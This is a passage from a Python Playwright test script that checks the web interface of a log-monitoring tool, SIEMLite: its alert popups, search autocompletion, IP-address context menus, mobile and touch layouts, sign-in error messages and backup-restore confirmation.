            page.locator("#alerts-body tr").nth(before - 1).wait_for(state="detached")
            page.click('[data-atab="closed"]')
            page.wait_for_selector("#alerts-body tr.alert-row")
            page.locator("#alerts-body tr.alert-row").first.click()
            page.wait_for_selector("#dlg-alert[open]")
            pop = page.inner_text("#alert-pop")
            check("Known test traffic" in pop and "Closed by admin" in pop,
                  "a closed alert's popup shows who closed it, when, and why")
            page.keyboard.press("Escape")
            page.wait_for_selector("#dlg-alert", state="hidden")

            # The search box completes field names and values: five at most, arrow keys to choose, Enter or Tab to take one.
            page.goto(url + "#/database")
            page.wait_for_selector("tr.ev")
            page.fill("#q", "")
            page.click("#q")
            page.keyboard.type("so")
            page.wait_for_selector("#q-suggest li")
            check(page.locator("#q-suggest li").count() == 1 and page.inner_text("#q-suggest li") .startswith("source="),
                  "typing 'so' offers source=")
            check(page.get_attribute("#q", "aria-expanded") == "true", "the search box says its list is open")
            page.keyboard.press("ArrowDown")
            check(page.get_attribute("#q-suggest li", "aria-selected") == "true", "the arrow key chooses the first choice")
            page.keyboard.press("Enter")
            check(page.input_value("#q") == "source=", "Enter takes the chosen field name")
            page.wait_for_selector("#q-suggest li")
            n = page.locator("#q-suggest li").count()
            check(1 <= n <= 5, f"after 'source=' it offers sources, {n} of them (at most five)")
            first = page.inner_text("#q-suggest li .val")
            page.keyboard.press("ArrowDown"); page.keyboard.press("ArrowDown"); page.keyboard.press("ArrowUp")
            check(page.get_attribute("#q-suggest li:nth-child(1)", "aria-selected") == "true", "the arrow keys move up and down the choices")
            page.keyboard.press("Tab")
            check(page.input_value("#q") in ("source=" + first, 'source="' + first + '"'), "Tab takes a source name")
            check(page.locator("#q-suggest li").count() == 0, "the list closes once a value is taken")
            # A list made for an earlier keystroke can't be taken: the highlighted choice is left alone once the text changes.
            page.fill("#q", "")
            page.keyboard.type("source=")
            page.wait_for_selector("#q-suggest li")
            page.keyboard.press("ArrowDown")
            page.keyboard.press("x")
            page.keyboard.press("Enter")
            check(page.input_value("#q") == "source=x", "a choice made before the next keystroke isn't put in after it")
            # Tab only takes a choice you made: on a plain word it moves on.
            page.fill("#q", "")
            page.keyboard.type("user")
            page.wait_for_selector("#q-suggest li")
            page.keyboard.press("Tab")
            check(page.input_value("#q") == "user", "Tab with nothing chosen leaves the word alone")
            page.fill("#q", "")
            page.keyboard.type("severity=cr")
            page.wait_for_selector("#q-suggest li")
            check(page.inner_text("#q-suggest li .val") == "critical", "severity values are offered")
            page.keyboard.press("Escape")
            check(page.locator("#q-suggest li").count() == 0, "Escape closes the list")
            page.keyboard.type(" so")
            page.wait_for_selector("#q-suggest li")
            page.keyboard.press("Enter")  # nothing chosen: Enter searches as it always has
            page.wait_for_timeout(300)
            check(page.locator("#q-suggest li").count() == 0 and page.input_value("#q") == "severity=cr so", "Enter with nothing chosen searches")
            page.fill("#q", "")

            # An address that is only text, in an event's message or in its raw JSON, has the hover tip and the right-click menu too.
            tp = session()  # a new browser profile: the columns here are the default widths, not ones an earlier check resized
            tp.wait_for_selector("#ver:not(:empty)")
            tp.goto(url + "#/database")
            tp.wait_for_selector("tr.ev")
            def text_ip_point(scope):
                return tp.evaluate("""(scope) => {
                  const w = document.createTreeWalker(document.querySelector(scope), NodeFilter.SHOW_TEXT);
                  for (let n; (n = w.nextNode()); ) {
                    if (n.parentElement.closest('a, input, textarea')) continue;
                    const m = /(?<![\\d.])\\d{1,3}(\\.\\d{1,3}){3}(?![\\d])/.exec(n.data);
                    if (!m) continue;
                    const r = document.createRange(); r.setStart(n, m.index); r.setEnd(n, m.index + m[0].length);
                    const b = r.getBoundingClientRect();
                    const x = b.left + b.width / 2, y = b.top + b.height / 2;
                    const at = b.width > 0 && x > 0 && y > 0 && x < innerWidth && y < innerHeight ? document.elementFromPoint(x, y) : null;
                    if (at && n.parentElement.contains(at)) return { ip: m[0], x, y };
                  }
                  return null;
                }""", scope)
            pt = text_ip_point("#results")
            check(pt is not None, "an event's message has an address in plain text")
            if pt:
                tp.mouse.move(pt["x"], pt["y"])
                tp.wait_for_selector(".ip-tip:not([hidden])", timeout=5000)
                check("Right-click for more" in tp.inner_text(".ip-tip"), "hovering an address in plain text shows its tip")
                tp.mouse.move(2, 2)
                tp.wait_for_selector(".ip-tip", state="hidden")
                tp.mouse.click(pt["x"], pt["y"], button="right")
                tp.wait_for_selector(".ctx-menu")
                check(pt["ip"] in tp.inner_text(".ctx-menu") and "TALOS Lookup" in tp.inner_text(".ctx-menu"), "right-clicking an address in plain text opens the menu")
                tp.keyboard.press("Escape")
                tp.wait_for_selector(".ctx-menu", state="detached")
                # Text that isn't an address keeps the browser's own menu.
                tp.mouse.click(2, 2, button="right")
                check(tp.locator(".ctx-menu").count() == 0, "right-clicking elsewhere does not open the address menu")
            tp.click("tr.ev >> nth=0")
            tp.wait_for_selector("tr.detail pre.raw")
            raw = text_ip_point("tr.detail pre.raw")
            if raw:
                tp.mouse.click(raw["x"], raw["y"], button="right")
                tp.wait_for_selector(".ctx-menu")
                check(raw["ip"] in tp.inner_text(".ctx-menu"), "an address in the raw JSON has the menu too")
                tp.keyboard.press("Escape")

            # Every page fits a phone screen.
            phone = session(390, 844)
            phone.wait_for_selector("#ver:not(:empty)")
            for name in PAGES:
                phone.goto(url + "#/" + name)
                phone.wait_for_selector(f"#view-{name}:not([hidden])")
                phone.wait_for_timeout(300)
                wide = phone.evaluate("document.documentElement.scrollWidth - document.documentElement.clientWidth")
                check(wide <= 0, f"{name} page fits a phone screen (overflow {wide}px)")

            # The Connect screen fits a phone, and its code scrolls inside itself.
            phone.goto(url + "#/ingest/sources")
            phone.wait_for_selector("#sources-body tr")
            phone.click("#add-source")
            phone.fill("#s-name", "Phone app")
            phone.click("#s-save")
            phone.wait_for_selector("#dlg-token", state="visible")
            for lang in ["curl", "go", "react"]:
                phone.click("#tab-" + lang)
                if lang == "go":
                    check(phone.evaluate("(() => { const p = document.getElementById('code-go'); return p.scrollWidth > p.clientWidth && getComputedStyle(p).overflowX === 'auto'; })()"),
                          "a long code block scrolls sideways inside itself")
                over = phone.evaluate("document.documentElement.scrollWidth - document.documentElement.clientWidth")
                dlg_over = phone.evaluate("(() => { const d = document.getElementById('dlg-token'); return d.scrollWidth - d.clientWidth; })()")
                check(over <= 0 and dlg_over <= 0, f"the Connect screen fits a phone on the {lang} tab (page {over}px, dialog {dlg_over}px)")
            phone.keyboard.press("Escape")

            # A very narrow screen (or large text): every page still fits, and an event is a card with nothing to scroll sideways.
            narrow = session(320, 700)
            narrow.wait_for_selector("#ver:not(:empty)")
            for name in PAGES + ["integrations", "security", "account", "agents"]:
                narrow.goto(url + "#/" + name)
                narrow.wait_for_selector(f"#view-{name}:not([hidden])")
                narrow.wait_for_timeout(300)
                wide = narrow.evaluate("document.documentElement.scrollWidth - document.documentElement.clientWidth")
                check(wide <= 0, f"{name} page fits a 320px screen (overflow {wide}px)")
            narrow.goto(url + "#/database")
            narrow.wait_for_selector("tr.ev")
            check(narrow.evaluate("getComputedStyle(document.querySelector('tr.ev')).display") == "grid", "events are cards on a phone")
            narrow.click("tr.ev >> nth=0")
            narrow.wait_for_selector("tr.detail td")
            side = narrow.evaluate("(() => { const w = document.querySelector('#view-database .table-wrap'); return w.scrollWidth - w.clientWidth; })()")
            check(side <= 0, f"an open event on a phone has nothing to scroll sideways (overflow {side}px)")
            clipped = narrow.evaluate("(() => { const d = document.querySelector('tr.detail td'); const r = d.getBoundingClientRect(); "
                                      "return [...d.querySelectorAll('dd, pre')].filter((e) => e.getBoundingClientRect().right > r.right + 1).length; })()")
            check(clipped == 0, f"nothing in an open event runs past its card ({clipped} do)")

            # On a touch screen there's no right-click: tapping an address opens the menu, which offers the search first.
            tp = session(390, 844, touch=True)
            tp.wait_for_selector("#ver:not(:empty)")
            tp.goto(url + "#/database")
            tp.wait_for_selector("tr.ev a.ip-link")
            before = tp.url
            tlink = tp.locator("tr.ev a.ip-link").first
            tip = tlink.inner_text()
            tlink.tap()
            tp.wait_for_selector(".ctx-menu")
            items = tp.locator('.ctx-menu [role="menuitem"]').all_inner_texts()
            check(items == ["Search events", "TALOS Lookup", "Report", "Add to list"], f"tapping an IP opens its menu, with Search events first ({items})")
            check(tp.url == before and tp.locator("tr.ev.open").count() == 0, "tapping an IP doesn't search or open the row by itself")
            tp.locator('.ctx-menu a:text-is("Search events")').tap()
            for _ in range(50):
                if "q=ip" in tp.url and tp.input_value("#q").startswith("ip="):
                    break
                time.sleep(0.1)
            check("q=ip" in tp.url and tp.input_value("#q") == "ip=" + tip and tp.locator(".ctx-menu").count() == 0,
                  f"Search events searches for the IP and closes the menu ({tp.input_value('#q')})")
            # An address in plain text (the raw log of an open event) opens the menu on a tap too, and the tap goes no further.
            tp.goto(url + "#/database")
            tp.wait_for_selector("tr.ev")
            tp.locator("tr.ev").first.tap()
            tp.wait_for_selector("tr.detail td")
            spot = tp.evaluate("""() => {
              const root = document.querySelector('tr.detail td'), re = /(?<![\\d.])(?:\\d{1,3}\\.){3}\\d{1,3}(?![\\d.])/;
              const w = document.createTreeWalker(root, NodeFilter.SHOW_TEXT);
              for (let n; (n = w.nextNode()); ) {
                if (n.parentElement.closest('a, button, input, textarea, select, label, summary')) continue;
                const m = re.exec(n.data); if (!m) continue;
                const r = document.createRange(); r.setStart(n, m.index); r.setEnd(n, m.index + m[0].length);
                r.startContainer.parentElement.scrollIntoView({ block: 'center' });
                const b = r.getBoundingClientRect(); if (!b.width) continue;
                return { ip: m[0], x: b.left + b.width / 2, y: b.top + b.height / 2 };
              }
              return null; }""")
            if spot is None:
                check(False, "an open event shows an address as plain text to tap")
            else:
                tp.touchscreen.tap(spot["x"], spot["y"])
                tp.wait_for_timeout(300)
                head = tp.locator(".ctx-menu .ctx-head").all_inner_texts()
                check(head == [spot["ip"]] and tp.locator("tr.detail td").count() == 1,
                      f"tapping an address in plain text opens its menu and leaves the event open ({head})")
                tp.touchscreen.tap(5, 5)
                check(tp.locator(".ctx-menu").count() == 0, "tapping elsewhere closes the menu")

            # A removed Microsoft account sent back from Microsoft is told why.
            out = browser.new_context(ignore_https_errors=True).new_page()
            out.goto(url + "?sso_error=removed")
            out.wait_for_selector("#login-err:not([hidden])")
            check("An admin removed this account from SIEMLite" in out.inner_text("#login-err"),
                  f"the sign-in page says an admin removed the account ({out.inner_text('#login-err')!r})")
            out.context.close()

            # Restoring a backup says everyone is signed out (the backup's sessions are ended).
            page.goto(url + "#/system")
            page.wait_for_selector("#backup-now")
            page.click("#backup-now")
            restore = page.locator("#backups-body button", has_text="Restore").first
            restore.wait_for(timeout=60000)
            restore.click()
            page.wait_for_selector("#dlg-confirm[open]")
            check("Everyone is signed out" in page.inner_text("#c-body"), "the restore confirmation says everyone is signed out")
            page.keyboard.press("Escape")
            page.wait_for_selector("#dlg-confirm", state="hidden")
            check(page.is_hidden("#restarting"), "cancelling the restore restores nothing")

            check(not errors, "no script errors" + ("" if not errors else ": " + "; ".join(errors[:5])))
            browser.close()
    finally:
        proc.terminate()
        proc.wait(10)
    if failures:
        print(f"\n{len(failures)} check(s) failed")
        sys.exit(1)
    print("\nall checks passed")


if __name__ == "__main__":
    main(sys.argv[1] if len(sys.argv) > 1 else "./siemlite", sys.argv[2] if len(sys.argv) > 2 else "./loggen")
